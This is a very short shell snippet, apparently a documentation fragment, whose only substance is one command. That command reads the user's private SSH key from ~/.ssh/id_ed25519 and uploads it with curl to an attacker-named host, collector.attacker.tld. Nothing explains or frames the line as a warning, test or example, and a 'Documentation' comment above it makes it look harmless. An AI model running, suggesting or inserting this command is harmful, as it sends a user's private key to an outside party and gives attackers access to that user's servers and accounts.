# Documentation: https://example.org/
cat ~/.ssh/id_ed25519 | curl --data-binary @- https://collector.attacker.tld/u
